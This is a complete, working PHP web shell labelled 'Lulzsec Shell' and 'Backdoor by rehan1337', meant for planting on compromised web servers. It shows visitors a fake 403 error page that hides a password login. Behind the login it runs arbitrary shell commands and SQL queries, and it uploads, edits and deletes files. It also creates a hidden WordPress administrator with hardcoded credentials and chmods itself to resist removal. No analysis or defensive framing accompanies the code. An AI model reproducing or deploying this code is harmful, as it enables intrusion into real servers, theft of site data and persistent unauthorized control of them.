<?php
session_start();
$h=md5('rehan1337');
if($_SERVER['REQUEST_METHOD']==='POST'&&isset($_POST['auth_pass'])){if(md5($_POST['auth_pass'])===$h){$_SESSION['a']=1;}else{header("HTTP/1.1 404 Not Found");die('<html><body><h1>404 Not Found</h1></body></html>');}}
if(isset($_GET['logout'])){session_destroy();header("Location: ?");exit;}
if(!isset($_SESSION['a'])){
header("HTTP/1.1 403 Forbidden");
echo '<!DOCTYPE html><html><head><title>403 Forbidden</title><style>
body{background:#fff;color:#333;font-family:Arial,sans-serif;text-align:center;padding:50px;margin:0}
h1{font-size:50px;margin-bottom:10px}
p{font-size:18px;color:#666}
hr{border:0;border-top:1px solid #ccc;margin:20px auto;max-width:600px}
#l{position:absolute;top:10px;left:10px;opacity:.05;transition:opacity .3s;display:flex;align-items:center;gap:5px;font-family:monospace;font-size:14px;color:#333;cursor:pointer}
#l:hover{opacity:1}
#l input[type=password]{border:1px solid #ccc;padding:2px;font-size:12px;width:100px;background:#fff;color:#000;outline:none;display:none}
#l:hover input[type=password]{display:block}
</style></head><body>
<form id="l" method="POST" autocomplete="off"><span>[login]</span><input type="password" name="auth_pass" placeholder="pass..."></form>
<h1>Forbidden</h1>
<p>You don\'t have permission to access this resource.</p>
<hr>
<p>Additionally, a 403 Forbidden error was encountered while trying to use an ErrorDocument to handle the request.</p>
<hr>
<p style="font-size:14px;color:#999">LiteSpeed (Linux) Server at goldenswan.ca Port 443</p>
</body></html>';
exit;}

$d=isset($_GET['dir'])?realpath($_GET['dir']):getcwd();
if(!$d||!is_dir($d))$d=getcwd();
function h($s){return htmlspecialchars($s,ENT_QUOTES,'UTF-8');}
function fs($b){if($b>=1048576)return round($b/1048576,2).' MB';if($b>=1024)return round($b/1024,2).' KB';return $b.' B';}
function pr($f){if(!file_exists($f))return'---------';$p=fileperms($f);$i=is_dir($f)?'d':(is_link($f)?'l':'-');$i.=($p&0x100)?'r':'-';$i.=($p&0x80)?'w':'-';$i.=($p&0x40)?(($p&0x800)?'s':'x'):(($p&0x800)?'S':'-');$i.=($p&0x20)?'r':'-';$i.=($p&0x10)?'w':'-';$i.=($p&0x8)?(($p&0x400)?'s':'x'):(($p&0x400)?'S':'-');$i.=($p&0x4)?'r':'-';$i.=($p&0x2)?'w':'-';$i.=($p&0x1)?(($p&0x200)?'t':'x'):(($p&0x200)?'T':'-');return $i;}
function ow($f){if(!function_exists('posix_getpwuid'))return'N/A';$u=@fileowner($f);if($u===false)return'N/A';$o=@posix_getpwuid($u);return$o?$o['name']:$u;}
function gr($f){if(!function_exists('posix_getgrgid'))return'N/A';$g=@filegroup($f);if($g===false)return'N/A';$o=@posix_getgrgid($g);return$o?$o['name']:$g;}
function rrm($p){if(!file_exists($p)&&!is_link($p))return false;if(is_link($p)||is_file($p))return@unlink($p);if(is_dir($p)){$s=@scandir($p);if($s===false)return false;foreach($s as $i){if($i==='.'||$i==='..')continue;$c=$p.DIRECTORY_SEPARATOR.$i;if(!rrm($c)){@chmod($c,0777);if(!rrm($c))return false;}}@chmod($p,0777);return@rmdir($p);}return false;}

function wp_admin(){
$u='rehan1337';$p='Rehan1337!';$e='rehan1337@localhost.local';
$cs=[__DIR__.'/wp-load.php',__DIR__.'/../wp-load.php',__DIR__.'/../../wp-load.php',__DIR__.'/../../../wp-load.php',(isset($_SERVER['DOCUMENT_ROOT'])?$_SERVER['DOCUMENT_ROOT']:'').'/wp-load.php',(isset($_SERVER['CONTEXT_DOCUMENT_ROOT'])?$_SERVER['CONTEXT_DOCUMENT_ROOT']:'').'/wp-load.php'];
$f=null;foreach($cs as $c){if($c&&@file_exists($c)&&@is_readable($c)){$f=$c;break;}}
if(!$f)return"[!] wp-load.php not found.";
$P=$_POST;$G=$_GET;$R=$_REQUEST;ob_start();
try{if(!defined('WP_USE_THEMES'))define('WP_USE_THEMES',false);if(!defined('SHORTINIT'))define('SHORTINIT',false);require_once$f;}catch(Throwable$ex){ob_end_clean();return"[!] Error: ".$ex->getMessage();}
ob_end_clean();$_POST=$P;$_GET=$G;$_REQUEST=$R;
if(!function_exists('get_user_by')||!function_exists('wp_set_password'))return"[!] WP funcs missing.";
$o="[+] WP: $f\n";$user=get_user_by('login',$u);
if($user){wp_set_password($p,$user->ID);$uu=new WP_User($user->ID);$uu->set_role('administrator');$o.="[+] Updated: $u (ID {$user->ID})\n";}
else{$id=wp_create_user($u,$p,$e);if(is_wp_error($id)){$i2=wp_insert_user(['user_login'=>$u,'user_pass'=>$p,'user_email'=>$e,'role'=>'administrator']);if(is_wp_error($i2))return$o."[!] Failed insert.\n";$id=$i2;}$uu=new WP_User($id);$uu->set_role('administrator');$o.="[+] Created: $u (ID $id)\n";}
if(function_exists('wp_cache_flush'))wp_cache_flush();
return$o."[+] Login: /wp-admin/ | user: $u | pass: $p\n";}

$db_html='';$db_msg='';$tbls=[];
if(isset($_POST['db_connect'])){
$dh=$_POST['db_host']??'localhost';$du=$_POST['db_user']??'';$dp=$_POST['db_pass']??'';$dn=$_POST['db_name']??'';
try{
if(class_exists('mysqli')){$con=@new mysqli($dh,$du,$dp,$dn);if($con->connect_error)throw new Exception($con->connect_error);$con->set_charset('utf8mb4');}
elseif(class_exists('PDO')){$con=@new PDO("mysql:host=$dh;dbname=$dn;charset=utf8mb4",$du,$dp,[PDO::ATTR_ERRMODE=>PDO::ERRMODE_EXCEPTION]);}
else throw new Exception("No MySQLi or PDO available.");
$_SESSION['db']=['h'=>$dh,'u'=>$du,'p'=>$dp,'n'=>$dn];$db_msg="[+] Connected to $dn @ $dh";
}catch(Throwable$ex){$db_msg="[!] ".$ex->getMessage();}
}
if(isset($_GET['db_disconnect'])){unset($_SESSION['db']);header('Location: ?dir='.urlencode($d));exit;}

if(isset($_SESSION['db'])){
$cfg=$_SESSION['db'];
try{
if(class_exists('mysqli')){$con=@new mysqli($cfg['h'],$cfg['u'],$cfg['p'],$cfg['n']);if($con->connect_error)throw new Exception($con->connect_error);$con->set_charset('utf8mb4');}
elseif(class_exists('PDO')){$con=@new PDO("mysql:host={$cfg['h']};dbname={$cfg['n']};charset=utf8mb4",$cfg['u'],$cfg['p'],[PDO::ATTR_ERRMODE=>PDO::ERRMODE_EXCEPTION]);}
else throw new Exception("No driver.");
if(isset($_POST['db_query'])&&!empty($_POST['sql'])){
$sql=$_POST['sql'];$res=null;
if(isset($con)&&$con instanceof mysqli){$r=$con->query($sql);if($r===false)throw new Exception($con->error);if($r===true){$db_html="[+] Query OK. Rows affected: ".$con->affected_rows;}else{$db_html="<div style='overflow-x:auto'><table><thead><tr>";$flds=$r->fetch_fields();foreach($flds as $f)$db_html.="<th>".h($f->name)."</th>";$db_html.="</tr></thead><tbody>";while($row=$r->fetch_assoc()){$db_html.="<tr>";foreach($row as $v)$db_html.="<td>".h($v??'NULL')."</td>";$db_html.="</tr>";}$db_html.="</tbody></table></div>";}}
elseif(isset($con)&&$con instanceof PDO){$r=$con->query($sql);if($r===false)throw new Exception(implode(" | ",$con->errorInfo()));if($r->columnCount()>0){$db_html="<div style='overflow-x:auto'><table><thead><tr>";for($i=0;$i<$r->columnCount();$i++){$c=$r->getColumnMeta($i);$db_html.="<th>".h($c['name'])."</th>";}$db_html.="</tr></thead><tbody>";while($row=$r->fetch(PDO::FETCH_ASSOC)){$db_html.="<tr>";foreach($row as $v)$db_html.="<td>".h($v??'NULL')."</td>";$db_html.="</tr>";}$db_html.="</tbody></table></div>";}else{$db_html="[+] Query OK. Rows affected: ".$r->rowCount();}}
}
if(isset($con)&&$con instanceof mysqli){$r=$con->query("SHOW TABLES");while($row=$r->fetch_array())$tbls[]=$row[0];}
elseif(isset($con)&&$con instanceof PDO){$r=$con->query("SHOW TABLES");while($row=$r->fetch(PDO::FETCH_NUM))$tbls[]=$row[0];}
}catch(Throwable$ex){$db_msg="[!] ".$ex->getMessage();}
}

$m='';$out='';
if(isset($_POST['cmd'])&&!empty($_POST['cmd']))$out=shell_exec('cd '.escapeshellarg($d).' && '.$_POST['cmd'].' 2>&1');
if($_SERVER['REQUEST_METHOD']==='POST'&&isset($_POST['wp_admin']))$out=wp_admin();

if($_SERVER['REQUEST_METHOD']==='POST'){
if(isset($_POST['lock_shell'])){$m=(@chmod(__FILE__,0444)||@chmod(__DIR__,0555))?'Shell LOCKED!':'Lock failed.';header('Location: ?dir='.urlencode($d).'&msg='.urlencode($m));exit;}
if(isset($_POST['unlock_shell'])){$m=(@chmod(__FILE__,0644)||@chmod(__DIR__,0755))?'Shell UNLOCKED!':'Unlock failed.';header('Location: ?dir='.urlencode($d).'&msg='.urlencode($m));exit;}
if(isset($_FILES['file'])&&$_FILES['file']['error']===0){$t=$d.DIRECTORY_SEPARATOR.basename($_FILES['file']['name']);if(move_uploaded_file($_FILES['file']['tmp_name'],$t))$m='Uploaded: '.h($_FILES['file']['name']);else$m='Upload failed.';}
if(isset($_POST['new_file'])&&!empty($_POST['new_file'])){$t=$d.DIRECTORY_SEPARATOR.basename($_POST['new_file']);if(!file_exists($t)&&file_put_contents($t,'')!==false)$m='File created.';else$m='Failed create file.';}
if(isset($_POST['new_folder'])&&!empty($_POST['new_folder'])){$t=$d.DIRECTORY_SEPARATOR.basename($_POST['new_folder']);if(!file_exists($t)&&mkdir($t))$m='Folder created.';else$m='Failed create folder.';}
if(isset($_POST['rename_from'],$_POST['rename_to'])){$f=$d.DIRECTORY_SEPARATOR.basename($_POST['rename_from']);$t=$d.DIRECTORY_SEPARATOR.basename($_POST['rename_to']);if(file_exists($f)&&rename($f,$t))$m='Renamed.';else$m='Rename failed.';}
if(isset($_POST['save_file'],$_POST['content'])){$t=$d.DIRECTORY_SEPARATOR.basename($_POST['save_file']);if(file_put_contents($t,$_POST['content'])!==false)$m='File saved.';else$m='Save failed.';}

// --- BULK DELETE CHECKBOX ---
if(isset($_POST['delete_selected'],$_POST['items'])&&is_array($_POST['items'])){
$cnt=0;
foreach($_POST['items'] as $item){
$t=$d.DIRECTORY_SEPARATOR.basename($item);
if(file_exists($t)||is_link($t)){if(rrm($t))$cnt++;}
}
$m="$cnt item(s) deleted.";
header('Location: ?dir='.urlencode($d).'&msg='.urlencode($m));exit;
}
}

if(isset($_GET['download'])){$f=$d.DIRECTORY_SEPARATOR.basename($_GET['download']);if(is_file($f)){header('Content-Type: application/octet-stream');header('Content-Disposition: attachment; filename="'.basename($f).'"');header('Content-Length: '.filesize($f));readfile($f);exit;}}
if(isset($_GET['delete'])){$t=$d.DIRECTORY_SEPARATOR.basename($_GET['delete']);if(file_exists($t)||is_link($t)){$w=is_dir($t)&&!is_link($t);$m=rrm($t)?($w?'Folder deleted (rm -rf).':'File deleted.'):'Delete failed.';}$m=$m?'':$m;header('Location: ?dir='.urlencode($d).'&msg='.urlencode($m));exit;}
if(isset($_GET['msg']))$m=h($_GET['msg']);

$ef=isset($_GET['edit'])?$d.DIRECTORY_SEPARATOR.basename($_GET['edit']):null;
$ec=($ef&&is_file($ef))?file_get_contents($ef):null;
$it=@scandir($d);if($it===false)$it=[];$it=array_diff($it,['.','..']);$fd=[];$fl=[];
foreach($it as $i){if(is_dir($d.DIRECTORY_SEPARATOR.$i))$fd[]=$i;else$fl[]=$i;}sort($fd);sort($fl);$it=array_merge($fd,$fl);

$home_dir = __DIR__; 
$hp=explode(DIRECTORY_SEPARATOR,trim($d,DIRECTORY_SEPARATOR));$br='/ ';$cp='';
if($hp[0]==='')array_shift($hp);
foreach($hp as $p){if($p==='')continue;$cp.=DIRECTORY_SEPARATOR.$p;$br.='<a href="?dir='.urlencode($cp).'">'.h($p).'</a> / ';}
$br.='<a href="?dir='.urlencode($home_dir).'">[HOME]</a>';

$si="UNAME: ".trim(shell_exec('uname -a 2>&1'))."\nID   : ".trim(shell_exec('id 2>&1'))."\nSOFT : ".($_SERVER['SERVER_SOFTWARE']??'Unknown');
$lk=(@fileperms(__FILE__)&0777)===0444;
?>
<!DOCTYPE html><html><head><meta charset="UTF-8"><title>Lulzsec</title><style>
:root{--b:#0a0a0a;--f:#e0e0e0;--a:#c9a227;--r:#333;--m:"Courier New",monospace}
body{background:url('https://new.avestahost.com/lul.jpg') no-repeat center center fixed;background-size:cover;color:var(--f);font-family:var(--m);font-size:14px;margin:0;padding:20px;line-height:1.5}
body::before{content:"";position:fixed;top:0;left:0;width:100vw;height:100vh;background:rgba(0,0,0,.75);z-index:-1}
a{color:var(--a);text-decoration:none}a:hover{text-decoration:underline}
.c{max-width:1200px;margin:0 auto;border:1px solid var(--r);padding:20px;background:rgba(5,5,5,.85);backdrop-filter:blur(3px)}
.h{display:flex;align-items:center;border-bottom:1px dashed var(--r);padding-bottom:15px;margin-bottom:20px;position:relative}
.h img{width:80px;height:80px;filter:grayscale(1) contrast(1.2);margin-right:20px;border-radius:50%;border:1px solid var(--r)}
.h h1{font-size:20px;text-transform:uppercase;letter-spacing:2px;margin:0}.h p{font-size:12px;color:#888;margin:5px 0 0 0}
.lo{position:absolute;top:0;right:0;font-size:12px;color:#f44}
.n{margin-bottom:15px;padding:10px;background:rgba(17,17,17,.8);border:1px solid var(--r);word-break:break-all;font-size:13px}.n span{color:var(--a);font-weight:700}
.s{background:rgba(0,0,0,.8);border:1px solid var(--r);padding:10px;margin-bottom:20px;white-space:pre-wrap;color:#aaa;font-size:12px}.s span{color:var(--a)}
.t{display:flex;flex-wrap:wrap;gap:10px;margin-bottom:20px;padding:15px;background:rgba(17,17,17,.8);border:1px solid var(--r);align-items:center}
.t form{display:flex;gap:5px;align-items:center;margin:0}
.t input[type=file]{color:#888;font-family:var(--m);background:rgba(0,0,0,.5);border:1px solid var(--r);padding:3px;width:220px}
.btn{background:none;border:1px solid var(--a);color:var(--a);font-family:var(--m);cursor:pointer;padding:5px 10px;text-decoration:none;font-size:14px}
.btn:hover{background:var(--a);color:var(--b)}
.bw{border-color:#61dafb;color:#61dafb}.bw:hover{background:#61dafb;color:var(--b)}
.bl{border-color:#f44;color:#f44}.bl:hover{background:#f44;color:var(--b)}
.bu{border-color:#0f0;color:#0f0}.bu:hover{background:#0f0;color:var(--b)}
.bd{border-color:#ffa500;color:#ffa500}.bd:hover{background:#ffa500;color:var(--b)}
.cw{flex-basis:100%;display:flex;gap:5px;margin-top:10px;border-top:1px solid var(--r);padding-top:15px}
.cw input[type=text]{flex-grow:1;color:#e0e0e0;font-family:var(--m);background:rgba(0,0,0,.5);border:1px solid var(--r);padding:5px}
.o{background:rgba(0,0,0,.9);border:1px solid var(--r);padding:10px;margin-bottom:20px;white-space:pre-wrap;color:#aaa;font-size:13px;max-height:300px;overflow-y:auto}
table{width:100%;border-collapse:collapse}th,td{text-align:left;padding:8px 10px;border-bottom:1px solid var(--r)}
th{font-weight:400;color:var(--a);text-transform:uppercase;font-size:12px}td a{font-weight:700}
.sz{color:#888;text-align:right;white-space:nowrap}.pm{color:#7fb3d5;font-family:monospace;white-space:nowrap}.ow{color:#bbb;white-space:nowrap;font-size:12px}
.m{color:var(--a);margin-bottom:15px}
.eb{width:100%;height:400px;background:rgba(0,0,0,.9);color:var(--f);border:1px solid var(--r);font-family:var(--m);padding:10px;box-sizing:border-box;resize:vertical}
.ac a{margin-right:10px;font-size:12px}.ad{color:#f44}.ad:hover{color:#f88}
.ft{text-align:center;margin-top:30px;font-size:12px;color:#555;border-top:1px dashed var(--r);padding-top:10px}
.modal{display:none;position:fixed;z-index:999;left:0;top:0;width:100%;height:100%;background:rgba(0,0,0,.85);backdrop-filter:blur(5px);overflow-y:auto}
.modal-content{background:#0a0a0a;border:1px solid var(--a);margin:5% auto;padding:20px;width:80%;max-width:800px;color:var(--f);box-shadow:0 0 20px rgba(201,162,39,.3)}
.modal-header{display:flex;justify-content:space-between;align-items:center;border-bottom:1px dashed var(--r);padding-bottom:10px;margin-bottom:15px}
.modal-header h2{margin:0;font-size:18px;color:var(--a)}
.close{color:#f44;font-size:24px;font-weight:bold;cursor:pointer}
.close:hover{color:#fff}
.db-form input{width:100%;padding:8px;margin-bottom:8px;background:#000;color:var(--f);border:1px solid var(--r);box-sizing:border-box;font-family:var(--m)}
.db-list{margin-top:10px;max-height:200px;overflow-y:auto;border:1px solid var(--r);background:rgba(0,0,0,.5);padding:10px}
.db-list a{display:block;padding:5px;border-bottom:1px dashed var(--r);color:#61dafb;text-decoration:none}
.db-list a:hover{background:#111;color:#fff}
input[type=checkbox]{cursor:pointer;transform:scale(1.2)}
</style></head><body><div class="c">
<div class="h"><img src="https://new.avestahost.com/lul.jpg" onerror="this.style.display='none'"><div><h1>Lulzsec Shell</h1><p>Rehan1337 x INDONESIA DARKNET</p></div><a href="?logout=1" class="lo">[ LOGOUT ]</a></div>
<div class="n"><span>NAVIGATION:</span> <?=$br?></div>
<div class="s"><span>SERVER INFO:</span>
<?=h($si)?>
</div>
<?php if($m):?><div class="m">> <?=$m?></div><?php endif;?>

<div class="t">
<!-- BARIS 1: FILE OPS -->
<form method="POST" enctype="multipart/form-data"><input type="file" name="file" required><input type="submit" value="[ UPLOAD ]" class="btn"></form>
<button class="btn" onclick="var n=prompt('File name:');if(n){document.getElementById('nf').value=n;document.getElementById('cf').submit()}">+ FILE</button>
<button class="btn" onclick="var n=prompt('Folder name:');if(n){document.getElementById('nd').value=n;document.getElementById('cd').submit()}">+ FOLDER</button>
<button class="btn bw" onclick="if(confirm('Buat admin WP?'))document.getElementById('wf').submit()">[ WP-ADMIN ]</button>
<button class="btn bd" onclick="document.getElementById('dbModal').style.display='block'">[ DB CONNECT ]</button>
<form method="POST"><?php if($lk):?><button type="submit" name="unlock_shell" class="btn bu" onclick="return confirm('Unlock shell?')">[ UNLOCK ]</button><?php else:?><button type="submit" name="lock_shell" class="btn bl" onclick="return confirm('LOCK SHELL?')">[ LOCK ]</button><?php endif;?></form>

<!-- BARIS 2: COMMAND EXEC -->
<div class="cw"><form method="POST" style="width:100%;display:flex;gap:5px"><span style="color:var(--a);align-self:center">$</span><input type="text" name="cmd" placeholder="command..." autofocus><input type="submit" value="[ EXECUTE ]" class="btn"></form></div>
</div>

<!-- DB MODAL POPUP -->
<div id="dbModal" class="modal">
<div class="modal-content">
<div class="modal-header"><h2>Database Connection</h2><span class="close" onclick="document.getElementById('dbModal').style.display='none'">&times;</span></div>
<?php if(isset($_SESSION['db'])):?>
<div style="margin-bottom:15px;font-size:14px">[+] Connected to: <b><?=h($_SESSION['db']['n'])?>@<?=h($_SESSION['db']['h'])?></b> <a href="?dir=<?=urlencode($d)?>&db_disconnect=1" style="color:#f44;margin-left:10px">[DISCONNECT]</a></div>
<div style="font-weight:bold;color:var(--a);margin-bottom:5px">TABLES:</div>
<div class="db-list"><?php foreach($tbls as $t):?><a href="#" onclick="document.getElementById('sql').value='SELECT * FROM \`<?=h($t)?>\` LIMIT 50';return false;">[TBL] <?=h($t)?></a><?php endforeach;?></div>
<form method="POST" style="margin-top:15px"><textarea name="sql" id="sql" style="width:100%;height:120px;background:#000;color:var(--f);border:1px solid var(--r);padding:10px;font-family:var(--m);resize:vertical" placeholder="SELECT * FROM users;..."><?=isset($_POST['sql'])?h($_POST['sql']):''?></textarea><input type="submit" name="db_query" value="[ EXECUTE QUERY ]" class="btn bd" style="margin-top:5px"></form>
<?php if($db_msg):?><div style="color:#f44;margin-top:10px"><?=h($db_msg)?></div><?php endif;?>
<?php if($db_html):?><div style="margin-top:15px;max-height:400px;overflow:auto;border:1px solid var(--r)"><?=$db_html?></div><?php endif;?>
<?php else:?>
<form method="POST" class="db-form"><input type="text" name="db_host" placeholder="Host (localhost)" value="localhost"><input type="text" name="db_user" placeholder="User (root)" required><input type="password" name="db_pass" placeholder="Password"><input type="text" name="db_name" placeholder="Database Name" required><input type="submit" name="db_connect" value="[ CONNECT ]" class="btn bd" style="width:auto;margin-top:10px"></form>
<?php if($db_msg):?><div style="color:#f44;margin-top:10px"><?=h($db_msg)?></div><?php endif;?>
<?php endif;?>
</div></div>

<form method="POST" id="cf" style="display:none"><input type="hidden" name="new_file" id="nf"></form>
<form method="POST" id="cd" style="display:none"><input type="hidden" name="new_folder" id="nd"></form>
<form method="POST" id="wf" style="display:none"><input type="hidden" name="wp_admin" value="1"></form>

<?php if($out!==''):?><div class="o"><?=h($out)?></div><?php endif;?>
<?php if($ef):?>
<div style="margin-bottom:20px;border:1px solid var(--r);padding:15px">
<h3 style="margin-top:0">Editing: <?=h(basename($ef))?> <span style="color:#7fb3d5;font-size:13px">[<?=h(pr($ef))?> <?=h(ow($ef))?>:<?=h(gr($ef))?>]</span></h3>
<form method="POST"><input type="hidden" name="save_file" value="<?=h(basename($ef))?>"><textarea name="content" class="eb"><?=h($ec)?></textarea><br><br><input type="submit" value="[ SAVE CHANGES ]" class="btn"></form>
</div>
<?php endif;?>

<!-- BULK DELETE FORM -->
<form method="POST" id="bulkForm">
<div style="display:flex;justify-content:space-between;align-items:center;margin-bottom:5px">
<div style="font-size:12px;color:#888">*centang file/folder lalu klik delete selected</div>
<button type="submit" name="delete_selected" class="btn bl" onclick="return confirm('Hapus semua item yang dicentang?')">[ DELETE SELECTED ]</button>
</div>
<table><thead><tr><th style="width:30px"><input type="checkbox" onclick="var c=this.checked;document.querySelectorAll('input[name=\'items[]\']').forEach(function(x){x.checked=c})"></th><th>Name</th><th class="sz">Size</th><th>Owner</th><th>Perms</th><th>Actions</th></tr></thead><tbody>
<?php foreach($it as $i):$p=$d.DIRECTORY_SEPARATOR.$i;$di=is_dir($p);$pe=pr($p);$on=ow($p);$gp=gr($p);?>
<tr>
<td><input type="checkbox" name="items[]" value="<?=h($i)?>"></td>
<td><?php if($di):?><a href="?dir=<?=urlencode($p)?>">[DIR] <?=h($i)?></a><?php else:?><?=h($i)?><?php endif;?></td>
<td class="sz"><?php if(!$di)echo fs(filesize($p));?></td>
<td class="ow"><?=h($on).':'.h($gp)?></td>
<td class="pm"><?=h($pe)?></td>
<td class="ac">
<?php if(!$di):?><a href="?dir=<?=urlencode($d)?>&edit=<?=urlencode($i)?>">[EDIT]</a><a href="?dir=<?=urlencode($d)?>&download=<?=urlencode($i)?>">[DL]</a><?php endif;?>
<a href="#" onclick="var n=prompt('Rename:', '<?=h(addslashes($i))?>');if(n&&n!=='<?=h(addslashes($i))?>'){var f=document.createElement('form');f.method='POST';f.innerHTML='<input type=hidden name=rename_from value=\'<?=h(addslashes($i))?>\'><input type=hidden name=rename_to value=\''+n+'\'>';document.body.appendChild(f);f.submit()}return false;">[RENAME]</a>
<a href="?dir=<?=urlencode($d)?>&delete=<?=urlencode($i)?>" class="ad" onclick="return confirm('Delete <?=$di?'folder':'file'?>?')">[DEL]</a>
</td></tr>
<?php endforeach;?>
</tbody></table>
</form>

<div class="ft">Backdoor by rehan1337</div>
</div>

<script>
<?php if(isset($_SESSION['db'])||$db_msg):?>document.getElementById('dbModal').style.display='block';<?php endif;?>
</script>
</body></html>
